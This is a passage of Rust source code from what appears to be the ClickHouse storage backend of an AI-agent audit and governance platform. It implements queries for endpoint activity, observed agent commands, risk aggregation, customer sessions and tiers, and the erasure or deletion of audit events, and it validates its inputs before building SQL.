            process_uid: u64,
            tier: String,
            policy_hash: String,
            decision_source: String,
            advice_raw: String,
        }

        let mut q = self.client.query(&sql);
        q = q.bind(tenant_uuid);
        q = q.bind(workspace_uuid);
        q = q.bind(project_uuid);
        if let Some(d) = device_uuid {
            q = q.bind(d);
        }

        let rows: Vec<ActivityRowWire> = q
            .fetch_all::<ActivityRowWire>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // Empty `JSONExtractString` returns `""` for absent paths. Convert
        // to `None` so the wire shape is clean (the FE drawer renders the
        // field iff present).
        fn empty_to_none(s: String) -> Option<String> {
            if s.is_empty() {
                None
            } else {
                Some(s)
            }
        }
        // `JSONExtractUInt` returns 0 for missing — but 0 is a meaningful
        // pid on some kernels. We treat 0 as "absent" deliberately to
        // align with the rest of the codebase's convention (a real
        // process never has pid 0); same for uid.
        fn nonzero_u64_to_u32(n: u64) -> Option<u32> {
            if n == 0 || n > u32::MAX as u64 {
                None
            } else {
                Some(n as u32)
            }
        }

        let mut out = Vec::with_capacity(rows.len());
        for r in rows {
            let ts = DateTime::<Utc>::from_timestamp_micros(r.ts)
                .unwrap_or_else(|| DateTime::<Utc>::from_timestamp(0, 0).unwrap_or_default());
            let advice = if r.advice_raw.is_empty() || r.advice_raw == "null" {
                None
            } else {
                serde_json::from_str::<serde_json::Value>(&r.advice_raw).ok()
            };
            out.push(EndpointActivityRow {
                event_id: r.event_id,
                ts,
                device_id: empty_to_none(r.device_id),
                kind: r.kind,
                sni: empty_to_none(r.sni),
                prompt_preview: empty_to_none(r.prompt_preview),
                verdict: empty_to_none(r.verdict),
                process_path: empty_to_none(r.process_path),
                process_pid: nonzero_u64_to_u32(r.process_pid),
                process_uid: nonzero_u64_to_u32(r.process_uid),
                tier: empty_to_none(r.tier),
                policy_hash: empty_to_none(r.policy_hash),
                decision_source: empty_to_none(r.decision_source),
                advice,
            });
        }
        Ok(out)
    }

    /// Task C — observed shell commands. Two round-trips (actions,
    /// unanalyzable) sharing the same scope predicates; see
    /// [`observed_commands_sql`]. Each bucket fetches `limit + 1` rows to
    /// set `truncated`.
    async fn query_observed_commands(
        &self,
        filter: &ObservedCommandsFilter,
    ) -> Result<ObservedCommands, AgentumError> {
        let parse = |what: &str, s: &str| {
            uuid::Uuid::parse_str(s)
                .map_err(|_| AgentumError::AuditQuery(format!("invalid {what} format: {s}")))
        };
        let tenant_uuid = parse("tenant_id", &filter.tenant_id)?;
        let workspace_uuid = parse("workspace_id", &filter.workspace_id)?;
        let project_uuid = parse("project_id", &filter.project_id)?;
        let agent_uuid = match filter.agent_id.as_deref() {
            Some(s) if !s.is_empty() => Some(parse("agent_id", s)?),
            _ => None,
        };
        let device_uuid = match filter.device_id.as_deref() {
            Some(s) if !s.is_empty() => Some(parse("device_id", s)?),
            _ => None,
        };
        let limit = filter.limit.clamp(1, OBSERVED_COMMANDS_MAX_LIMIT) as usize;
        let (actions_sql, unanalyzable_sql) = observed_commands_sql(
            agent_uuid.is_some(),
            device_uuid.is_some(),
            filter.from_ts.timestamp_micros(),
            filter.to_ts.timestamp_micros(),
            limit as u64 + 1,
        );

        let bind_scope = |sql: &str| {
            let mut q = self
                .client
                .query(sql)
                .bind(tenant_uuid)
                .bind(workspace_uuid)
                .bind(project_uuid);
            if let Some(a) = agent_uuid {
                q = q.bind(a);
            }
            if let Some(d) = device_uuid {
                q = q.bind(d);
            }
            q
        };

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct ActionWire {
            agent_id: String,
            action: String,
            cnt: u64,
            last_seen: i64,
            example: String,
            last_host: String,
            example_facts: String,
            allowed: u64,
            denied: u64,
            would_block: u64,
            forbid: u64,
        }
        #[derive(clickhouse::Row, serde::Deserialize)]
        struct UnanalyzableWire {
            agent_id: String,
            tool: String,
            reason: String,
            cnt: u64,
            last_seen: i64,
            example: String,
        }

        let mut action_rows: Vec<ActionWire> = bind_scope(&actions_sql)
            .fetch_all::<ActionWire>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        let mut unanalyzable_rows: Vec<UnanalyzableWire> = bind_scope(&unanalyzable_sql)
            .fetch_all::<UnanalyzableWire>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let truncated = action_rows.len() > limit || unanalyzable_rows.len() > limit;
        action_rows.truncate(limit);
        unanalyzable_rows.truncate(limit);

        let non_empty = |s: String| if s.is_empty() { None } else { Some(s) };
        Ok(ObservedCommands {
            actions: action_rows
                .into_iter()
                .map(|r| ObservedCommandRow {
                    agent_id: r.agent_id,
                    action: r.action,
                    count: r.cnt,
                    last_seen: datetime_from_micros(r.last_seen),
                    example_command_redacted: non_empty(r.example),
                    host: non_empty(r.last_host),
                    example_facts: serde_json::from_str::<serde_json::Value>(&r.example_facts)
                        .ok()
                        .filter(serde_json::Value::is_object),
                    allowed: r.allowed,
                    denied: r.denied,
                    would_block: r.would_block,
                    forbid: r.forbid,
                })
                .collect(),
            unanalyzable: unanalyzable_rows
                .into_iter()
                .map(|r| UnanalyzableCommandRow {
                    agent_id: r.agent_id,
                    tool: r.tool,
                    reason: r.reason,
                    count: r.cnt,
                    last_seen: datetime_from_micros(r.last_seen),
                    example_command_redacted: non_empty(r.example),
                })
                .collect(),
            truncated,
        })
    }

    /// Task 1.2 — ClickHouse impl for `query_risk_aggregates`.
    ///
    /// Issues a single aggregation query against `audit_events`, grouped by
    /// the scope-appropriate child column. Each group is reduced to a
    /// `RiskBand` via four signal axes (Shield health, alert firings,
    /// anomaly events, HITL wait times). Children are sorted worst-band-first
    /// with a deterministic tiebreaker.
    ///
    /// The four `audit_events` columns (`severity_band`, `health_state`,
    /// `anomaly_kind`, `hitl_wait_seconds`) are added to the table by
    /// `ensure_schema` in this same impl block. Pre-existing rows carry
    /// the default values (`'' / 0`) and contribute zero counts to all
    /// signals, which is correct (they predate the risk-tracking feature).
    async fn query_risk_aggregates(
        &self,
        filter: RiskAggregateFilter,
    ) -> Result<RiskAggregateResult, AgentumError> {
        use agentum_core::models::project::ProjectKind;

        let since_micros = filter.since.timestamp_micros();
        let until_micros = filter.until.timestamp_micros();

        // Dispatch by (scope, project_kind). Cloud-plane scopes and agent-mode
        // projects stay on `audit_events`; endpoint-mode projects and fleets
        // route to `endpoint_audit_events` (Tasks 9-11). `None` project_kind is
        // treated as Agent (backward-compatible default).
        let route = match (
            filter.scope,
            filter.project_kind.unwrap_or(ProjectKind::Agent),
        ) {
            (RiskScope::Tenant, _) | (RiskScope::Workspace, _) => RiskQueryRoute::Cloud,
            // W3-S1: Infra is behaviourally inert — same route as Agent (Cloud).
            (RiskScope::Project, ProjectKind::Agent | ProjectKind::Infra) => RiskQueryRoute::Cloud,
            (RiskScope::Project, ProjectKind::Endpoint) => RiskQueryRoute::EndpointProject,
            (RiskScope::Fleet, _) => RiskQueryRoute::EndpointFleet,
        };

        match route {
            RiskQueryRoute::EndpointProject => {
                // Implemented in Task 9 (Project scope, GROUP BY fleet_id).
                return self
                    .query_risk_endpoint_project(&filter, since_micros, until_micros)
                    .await;
            }
            RiskQueryRoute::EndpointFleet => {
                // Implemented in Task 10 (Fleet scope, GROUP BY device_id).
                return self
                    .query_risk_endpoint_fleet(&filter, since_micros, until_micros)
                    .await;
            }
            RiskQueryRoute::Cloud => {}
        }

        // ── Cloud plane: existing `audit_events` aggregation ────────────────
        // Map scope → (scope_filter_col, group_by_col).
        // `scope_filter_col` is the column we equate to `filter.parent_id`;
        // `group_by_col` is the column we group by to produce child rows.
        let (scope_col, group_by_col) = match filter.scope {
            RiskScope::Tenant => ("tenant_id", "workspace_id"),
            RiskScope::Workspace => ("workspace_id", "project_id"),
            RiskScope::Project => ("project_id", "fleet_id"),
            RiskScope::Fleet => ("fleet_id", "device_id"),
        };

        // All group-by columns (workspace_id, project_id, fleet_id, device_id) are
        // Nullable(String) in ClickHouse. Exclude NULL/empty groups so the decoder
        // never sees a 1-byte null marker where a UUID-shaped string is expected.
        let having_clause = format!(
            " HAVING {group_col} IS NOT NULL AND {group_col} != ''",
            group_col = group_by_col
        );

        // Column names are code-controlled constants; no user input reaches here.
        // parent_id filter is only applied when Some(_); Tenant scope passes
        // None (rows are already tenant-scoped by the tenant_id filter).
        let (where_parent, bind_parent) = match filter.parent_id {
            Some(_) => (format!(" AND {scope_col} = ?", scope_col = scope_col), true),
            None => (String::new(), false),
        };

        let sql = format!(
            "SELECT \
                CAST({group_col} AS String) AS child_id, \
                countIf(health_state = 'shield_broken')  AS shield_broken, \
                countIf(health_state = 'shield_quiet')   AS shield_quiet, \
                countIf(severity_band = 'critical')      AS alerts_critical, \
                countIf(severity_band = 'high')          AS alerts_high, \
                countIf(anomaly_kind = 'new_capability') AS anomaly_new_capability, \
                countIf(hitl_wait_seconds > 1800)        AS hitl_waiting_long \
             FROM audit_events \
             WHERE tenant_id = ? \
               AND ts >= fromUnixTimestamp64Micro(?) AND ts < fromUnixTimestamp64Micro(?){where_parent} \
             GROUP BY {group_col}{having_clause}",
            group_col = group_by_col,
            where_parent = where_parent,
            having_clause = having_clause,
        );

        // Wire row — matches the SELECT shape exactly.
        // child_id is decoded as a non-nullable String. The RowBinary wire type is
        // determined by the column's *declared* type, not by the row values: a bare
        // `{group_col} AS child_id` projects the underlying Nullable(String) and the
        // decoder expects a 1-byte null marker, producing a "not enough data"
        // mismatch. `CAST({group_col} AS String)` forces a non-nullable String on the
        // wire (same fix as query_risk_endpoint_project). The HAVING clause still
        // excludes NULL/empty groups; we parse to Uuid in the map below.
        #[derive(clickhouse::Row, serde::Deserialize)]
        struct RawRow {
            child_id: String,
            shield_broken: u64,
            shield_quiet: u64,
            alerts_critical: u64,
            alerts_high: u64,
            anomaly_new_capability: u64,
            hitl_waiting_long: u64,
        }

        let mut q = self
            .client
            .query(&sql)
            .bind(filter.tenant_id)
            .bind(since_micros)
            .bind(until_micros);
        if bind_parent {
            q = q.bind(filter.parent_id.unwrap());
        }

        let rows: Vec<RawRow> = q
            .fetch_all::<RawRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let name_label = filter.scope.child_kind().to_string();

        let mut children: Vec<RiskChildAgg> = rows
            .into_iter()
            .filter_map(|r| {
                // Skip rows whose group-by id isn't a valid UUID. The HAVING
                // clause already excluded NULL/empty, but the column is a
                // free-form String at the storage layer.
                let entity_id = Uuid::parse_str(&r.child_id).ok()?;
                let signals = RiskSignalCounts {
                    shield_broken: r.shield_broken,
                    shield_quiet: r.shield_quiet,
                    alerts_critical: r.alerts_critical,
                    alerts_high: r.alerts_high,
                    anomaly_new_capability: r.anomaly_new_capability,
                    hitl_waiting_long: r.hitl_waiting_long,
                };
                let band = band_from_risk_counts(&signals);
                Some(RiskChildAgg {
                    entity_id,
                    name: name_label.clone(),
                    band,
                    signals,
                })
            })
            .collect();

        // Sort: worst band first; tiebreak by (alerts_critical + alerts_high) count desc,
        // then entity_id ascending for a stable deterministic order.
        children.sort_by(|a, b| {
            risk_band_ord(b.band)
                .cmp(&risk_band_ord(a.band))
                .then(
                    (b.signals.alerts_critical + b.signals.alerts_high)
                        .cmp(&(a.signals.alerts_critical + a.signals.alerts_high)),
                )
                .then(a.entity_id.cmp(&b.entity_id))
        });

        let overall_counts = risk_sum_counts(&children);
        let overall_band = children
            .iter()
            .map(|c| c.band)
            .fold(RiskBand::Ok, RiskBand::max);

        Ok(RiskAggregateResult {
            overall_band,
            overall_counts,
            children,
        })
    }

    async fn erase_events_by_id(
        &self,
        tenant_id: &str,
        event_ids: &[String],
        columns: &[&str],
    ) -> Result<u64, AgentumError> {
        if event_ids.is_empty() || columns.is_empty() {
            return Ok(0);
        }
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        // Validate both columns and event_ids are template-safe. Columns
        // come from an in-crate constant; event_ids are UUIDs written by
        // the pipeline. Reject anything else before inlining.
        for c in columns {
            if !c.chars().all(|ch| ch.is_ascii_lowercase() || ch == '_') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid erase column: {c}"
                )));
            }
        }
        for id in event_ids {
            if !id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!("invalid event_id: {id}")));
            }
        }
        let set_clause = columns
            .iter()
            .map(|c| format!("{c} = '[ERASED]'"))
            .collect::<Vec<_>>()
            .join(", ");
        let in_list = event_ids
            .iter()
            .map(|id| format!("'{id}'"))
            .collect::<Vec<_>>()
            .join(",");
        // ClickHouse `ALTER TABLE ... UPDATE` is asynchronous. Same
        // caveat as `delete_tenant_events_older_than`: the mutation is
        // observable after the next merge. Idempotent under retry.
        let sql = format!(
            "ALTER TABLE audit_events UPDATE {set_clause} \
             WHERE tenant_id = '{tenant_id}' AND event_id IN ({in_list})"
        );
        self.client
            .query(&sql)
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        // CH's ALTER UPDATE doesn't surface an affected-rows count
        // through the client; we approximate with the snapshot size,
        // which is what callers need for telemetry anyway.
        Ok(event_ids.len() as u64)
    }

    async fn delete_events_by_id(
        &self,
        tenant_id: &str,
        event_ids: &[String],
    ) -> Result<u64, AgentumError> {
        if event_ids.is_empty() {
            return Ok(0);
        }
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        for id in event_ids {
            if !id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!("invalid event_id: {id}")));
            }
        }
        let in_list = event_ids
            .iter()
            .map(|id| format!("'{id}'"))
            .collect::<Vec<_>>()
            .join(",");
        // `ALTER TABLE ... DELETE` is the CH primitive for row removal
        // that respects the sort key (unlike `ALTER UPDATE` which
        // forbids mutating key columns). Asynchronous — rows visible
        // until the next merge. Idempotent across retry; re-deleting
        // an already-gone row is a no-op on the server.
        let sql = format!(
            "ALTER TABLE audit_events DELETE \
             WHERE tenant_id = '{tenant_id}' AND event_id IN ({in_list})"
        );
        self.client
            .query(&sql)
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(event_ids.len() as u64)
    }

    async fn query_for_subject(
        &self,
        tenant_id: &str,
        candidates: &[String],
        limit: u32,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if candidates.is_empty() {
            return Ok(Vec::new());
        }
        // ClickHouse `fetch_all::<T>()` only accepts positional `?` parameters
        // through its own bind mechanism; inline the sanitised IN-list to
        // match the existing `query()` convention.  Each candidate must not
        // contain a single quote (PII-safe pattern inherited from `query`).
        let mut quoted: Vec<String> = Vec::with_capacity(candidates.len());
        for c in candidates {
            // ch_string_safe guards against both ' and \ (for allow_backslash_escapes=1).
            if !ch_string_safe(c) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid subject candidate: {c}"
                )));
            }
            quoted.push(format!("'{c}'"));
        }
        let in_list = quoted.join(",");
        let sql = format!(
            "SELECT ?fields FROM audit_events \
             WHERE tenant_id = '{tenant_id}' AND ( \
               user_email IN ({in_list}) \
               OR user_id IN ({in_list}) \
               OR actor IN ({in_list}) \
             ) \
             ORDER BY ts DESC LIMIT {limit}",
        );
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<ClickHouseAuditRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        rows.into_iter()
            .map(AuditEvent::try_from)
            .collect::<Result<Vec<_>, _>>()
    }

    async fn list_customer_sessions(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        limit: u32,
    ) -> Result<Vec<CustomerSessionRow>, AgentumError> {
        // Δ-SESSIONS — single-pass aggregation over `audit_events`
        // grouped by `session_id`. Mirrors the `query` builder's
        // dim-pushdown pattern (sorted bind order + ensure_dim_column_exists +
        // ch_string_safe on scalar predicates). The HAVING drops
        // sessionless rows (events emitted outside any session) — those
        // belong on the Audit tab, not the Sessions list.
        validate_dim_filters(dim)?;

        // Defence-in-depth shape check on identifiers that the SQL
        // builder format!-interpolates. Same rule as `query`/`count`.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if let Some(a) = agent_id {
            if !a.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
        }
        if let Some(p) = project_id {
            if !p.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid project_id format: {p}"
                )));
            }
        }

        let mut conditions: Vec<String> = vec![format!("tenant_id = '{tenant_id}'")];
        if let Some(a) = agent_id {
            conditions.push(format!("agent_id = '{a}'"));
        }
        if let Some(p) = project_id {
            conditions.push(format!("project_id = '{p}'"));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }

        let mut dim_sorted: Vec<(&String, &String)> = dim.iter().collect();
        dim_sorted.sort_by(|a, b| a.0.cmp(b.0));
        for (key, _) in &dim_sorted {
            self.ensure_dim_column_exists(key).await?;
            conditions.push(format!("dim_{key} = ?"));
        }

        // U2 fix round 1 — dry runs are not events or denies.
        conditions.push(CH_NOT_SIMULATION.to_string());
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let safe_limit = limit.min(500);
        let sql = format!(
            "SELECT \
               session_id, \
               toUnixTimestamp(min(ts))  AS first_seen_ts, \
               toUnixTimestamp(max(ts))  AS last_seen_ts, \
               toUInt64(count())         AS event_count, \
               toUInt64(countIf(outcome = 'blocked')) AS denied_count, \
               arraySlice(arrayDistinct(groupArray(tool)), 1, 16) AS tools \
             FROM audit_events \
             {where_clause} \
             GROUP BY session_id \
             HAVING session_id != '' \
             ORDER BY last_seen_ts DESC \
             LIMIT {safe_limit}",
        );

        let mut q = self.client.query(&sql);
        for (_, value) in &dim_sorted {
            q = q.bind(*value);
        }

        // Field names of `CustomerSessionRowCh` MUST match the SQL
        // aliases above — the `clickhouse::Row` derive uses serde
        // field names as column names.
        #[derive(serde::Deserialize, clickhouse::Row)]
        struct CustomerSessionRowCh {
            session_id: String,
            first_seen_ts: u32,
            last_seen_ts: u32,
            event_count: u64,
            denied_count: u64,
            tools: Vec<String>,
        }
        let rows = q
            .fetch_all::<CustomerSessionRowCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse aggregate: {e}")))?;

        Ok(rows
            .into_iter()
            .map(|r| CustomerSessionRow {
                session_id: r.session_id,
                first_seen_at: DateTime::<Utc>::from_timestamp(r.first_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
                last_seen_at: DateTime::<Utc>::from_timestamp(r.last_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
                event_count: r.event_count,
                denied_count: r.denied_count,
                tools: r.tools,
            })
            .collect())
    }

    async fn distinct_dim_values(
        &self,
        tenant_id: &str,
        dim_column: &str,
        search: Option<&str>,
        limit: u32,
    ) -> Result<Vec<DistinctDimValue>, AgentumError> {
        // Defence-in-depth shape check on the tenant id that the SQL
        // builder format!-interpolates. Same rule as `query`/`count`/
        // `list_customer_sessions`.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        // `dim_column` is a caller-built `dim_<key>` (regex-validated dim
        // name), but guard defensively before interpolation — same injection
        // boundary the scalar `query` predicates use.
        if !ch_string_safe(dim_column) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid dim column: {dim_column}"
            )));
        }
        // Optional operator-supplied search is interpolated into a LIKE,
        // so it passes the same `'`/`\` breakout guard.
        if let Some(s) = search {
            if !ch_string_safe(s) {
                return Err(AgentumError::AuditQuery(
                    "invalid dim search value".to_string(),
                ));
            }
        }

        // `toString(<dim_column>)` — the `dim_*` cols are
        // `LowCardinality(String)`; the `clickhouse` 0.11 decoder reads
        // LowCardinality into an empty String without it (proven in LOG-R3).
        let search_clause = match search {
            Some(s) if !s.is_empty() => {
                format!(" AND toString({dim_column}) LIKE '%{s}%'")
            }
            _ => String::new(),
        };
        let safe_limit = limit.min(500);
        let sql = format!(
            "SELECT \
               toString({dim_column})    AS value, \
               toUnixTimestamp(min(ts))  AS first_seen_ts, \
               toUnixTimestamp(max(ts))  AS last_seen_ts, \
               toInt64(count())          AS event_count \
             FROM audit_events \
             WHERE tenant_id = '{tenant_id}' AND toString({dim_column}) != ''{search_clause} \
             GROUP BY value \
             ORDER BY event_count DESC \
             LIMIT {safe_limit}",
        );

        // Field names MUST match the SQL aliases above — the
        // `clickhouse::Row` derive uses serde field names as column names.
        // `ts` decodes as `UInt32` Unix seconds (mirrors
        // `list_customer_sessions`'s `CustomerSessionRowCh`).
        #[derive(serde::Deserialize, clickhouse::Row)]
        struct DistinctDimValueCh {
            value: String,
            first_seen_ts: u32,
            last_seen_ts: u32,
            event_count: i64,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<DistinctDimValueCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse distinct_dim: {e}")))?;

        Ok(rows
            .into_iter()
            .map(|r| DistinctDimValue {
                value: r.value,
                first_seen: DateTime::<Utc>::from_timestamp(r.first_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
                last_seen: DateTime::<Utc>::from_timestamp(r.last_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
                event_count: r.event_count,
            })
            .collect())
    }

    async fn session_governed_tiers(
        &self,
        tenant_id: &str,
        session_ids: &[String],
        customer_col: Option<&str>,
    ) -> Result<HashMap<String, SessionGovernedTier>, AgentumError> {
        // LOG-R3 Fix A — ONE batched aggregation projecting the governed
        // customer + end-user tier onto a page of sessions. `argMax(..., ts)`
        // takes the latest governed value per session.
        //
        // M3/G14 — `cust_col` is the tenant/agent-declared customer dimension
        // column (`dim_<primary_key>`), defaulting to the legacy
        // `dim_derived_customer`. It is re-validated as a legal `dim_*`
        // identifier before any interpolation (defence-in-depth over the
        // caller's `dim_<sanitized>` construction).
        if session_ids.is_empty() {
            return Ok(HashMap::new());
        }
        let cust_col = customer_col.unwrap_or("dim_derived_customer");
        if !ch_column_safe(cust_col) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid customer column: {cust_col}"
            )));
        }
        // `tenant_id` is format!-interpolated — same shape check the other
        // aggregate builders (`list_customer_sessions`) apply.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        // `dim_derived_customer` / `dim_user_tier` are per-tenant dimension
        // columns; when a tenant never declared them the columns are absent.
        // Return empty rather than error so the Sessions view degrades to
        // "no customer/tier" instead of 500-ing.
        if self.column_type(cust_col).await?.is_none()
            || self.column_type("dim_user_tier").await?.is_none()
        {
            return Ok(HashMap::new());
        }
        // The `clickhouse` 0.11 client does NOT expand positional `?` binds
        // inside an `IN (...)` list — each `?` stays unfilled and the query
        // matches 0 rows. Build the in-list by validated single-quoted
        // interpolation, the same pattern the agent_id/event_type/project_id
        // in-lists use (`ch_string_safe` rejects `'`/`\` breakout). session_id
        // values are our own JWT-jti / topic strings; drop any unsafe value
        // rather than 500 the whole page.
        let in_list = session_ids
            .iter()
            .filter(|s| ch_string_safe(s))
            .map(|s| format!("'{s}'"))
            .collect::<Vec<_>>()
            .join(",");
        if in_list.is_empty() {
            return Ok(HashMap::new());
        }
        // `dim_*` columns are `LowCardinality(String)`; the `clickhouse` 0.11
        // RowBinary decoder mis-reads LowCardinality into an empty String, so
        // wrap the projected values in `toString(...)` to force a plain String
        // (same pattern the device/fleet aggregates use — see `toString(...)`
        // / `CAST(... AS String)` elsewhere in this file). Without it the query
        // matches server-side but every `customer`/`tier` decodes to "".
        let sql = format!(
            "SELECT \
               session_id, \
               toString(argMax({cust_col}, ts)) AS customer, \
               toString(argMax(dim_user_tier, ts))        AS tier \
             FROM audit_events \
             WHERE tenant_id = '{tenant_id}' \
               AND session_id IN ({in_list}) \
               AND {cust_col} != '' \
             GROUP BY session_id"
        );

        // Field names MUST match the SQL aliases — `clickhouse::Row` uses
        // serde field names as column names.
        #[derive(serde::Deserialize, clickhouse::Row)]
        struct SessionTierRowCh {
            session_id: String,
            customer: String,
            tier: String,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<SessionTierRowCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse session tiers: {e}")))?;

        Ok(rows
            .into_iter()
            .map(|r| {
                (
                    r.session_id,
                    SessionGovernedTier {
                        customer: r.customer,
                        tier: r.tier,
                    },
                )
            })
            .collect())
    }

    async fn customer_governed_tiers(
        &self,
        tenant_id: &str,
        values: &[String],
        customer_col: Option<&str>,
    ) -> Result<HashMap<String, String>, AgentumError> {
        // LOG-R3 Fix B — ONE batched lookup of the governed end-user tier per
        // customer value, matched against whichever of `dim_customer_id` /
        // `dim_derived_customer` the tenant materialised (UNION ALL keeps it a
        // single round-trip).
        //
        // M3/G14 — when the tenant/agent declared a customer dimension whose
        // column (`dim_<primary_key>`) is neither of the legacy names, PREPEND
        // a branch for it (so its tier wins the `or_insert` below) while
        // KEEPING the legacy branches for back-compat.
        if values.is_empty() {
            return Ok(HashMap::new());
        }
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        // B2B2B-TIER-FIRSTCLASS P2 — read the always-present top-level `user_tier`
        // column, NOT the per-tenant-materialised `dim_user_tier` (which most
        // tenants never materialise, so the previous read returned nothing). The
        // top-level `user_tier` column is added unconditionally by
        // `ensure_schema` (see the `ADD COLUMN IF NOT EXISTS user_tier` above), so
        // this fallback path is at least correct when it fires. Note this remains
        // a LAST-RESORT fallback: the operator-declared `customer_tier_map`
        // (Postgres) is the authoritative display source in the handlers.
        if self.column_type("user_tier").await?.is_none() {
            return Ok(HashMap::new());
        }
        // Declared customer-dimension column: valid only when it is a legal
        // `dim_*` identifier, differs from the legacy names, and is actually
        // materialised for this tenant.
        let dynamic_col: Option<&str> = match customer_col {
            Some(c)
                if c != "dim_customer_id" && c != "dim_derived_customer" && ch_column_safe(c) =>
            {
                if self.column_type(c).await?.is_some() {
                    Some(c)
                } else {
                    None
                }
            }
            _ => None,
        };
        let has_customer_id = self.column_type("dim_customer_id").await?.is_some();
        let has_derived = self.column_type("dim_derived_customer").await?.is_some();
        if dynamic_col.is_none() && !has_customer_id && !has_derived {
            return Ok(HashMap::new());
        }

        // The `clickhouse` 0.11 client does not expand positional `?` binds in
        // an `IN (...)` list (→ 0 matches), so interpolate a validated
        // single-quoted in-list (`ch_string_safe` rejects `'`/`\` breakout),
        // matching the agent_id/event_type in-list pattern elsewhere here.
        let in_list = values
            .iter()
            .filter(|s| ch_string_safe(s))
            .map(|s| format!("'{s}'"))
            .collect::<Vec<_>>()
            .join(",");
        if in_list.is_empty() {
            return Ok(HashMap::new());
        }
        let mut branches: Vec<String> = Vec::new();
        if let Some(dyn_col) = dynamic_col {
            // Prepended so a tier resolved off the declared customer dimension
            // wins the first-non-empty `or_insert` below.
            branches.push(format!(
                "SELECT toString({dyn_col}) AS v, \
                        toString(argMax(user_tier, ts)) AS tier \
                 FROM audit_events \
                 WHERE tenant_id = '{tenant_id}' AND {dyn_col} IN ({in_list}) \
                   AND user_tier != '' \
                 GROUP BY v"
            ));
        }
        if has_customer_id {
            branches.push(format!(
                // `toString(...)` forces plain String off the LowCardinality
                // `dim_*` columns (the 0.11 crate decodes LowCardinality empty).
                "SELECT toString(dim_customer_id) AS v, \
                        toString(argMax(user_tier, ts)) AS tier \
                 FROM audit_events \
                 WHERE tenant_id = '{tenant_id}' AND dim_customer_id IN ({in_list}) \
                   AND user_tier != '' \
                 GROUP BY v"
            ));
        }
        if has_derived {
            branches.push(format!(
                "SELECT toString(dim_derived_customer) AS v, \
                        toString(argMax(user_tier, ts)) AS tier \
                 FROM audit_events \
                 WHERE tenant_id = '{tenant_id}' AND dim_derived_customer IN ({in_list}) \
                   AND user_tier != '' \
                 GROUP BY v"
            ));
        }
        let sql = branches.join(" UNION ALL ");

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct CustomerTierRowCh {
            v: String,
            tier: String,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<CustomerTierRowCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse customer tiers: {e}")))?;

        let mut out: HashMap<String, String> = HashMap::new();
        for r in rows {
            if r.v.is_empty() {
                continue;
            }
            // First non-empty tier per value wins (customer_id branch is first).
            out.entry(r.v).or_insert(r.tier);
        }
        Ok(out)
    }

    async fn list_customer_tool_usage(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        limit: u32,
    ) -> Result<Vec<CustomerToolUsageRow>, AgentumError> {
        // Δ-TOOLS — same shape as `list_customer_sessions` but the
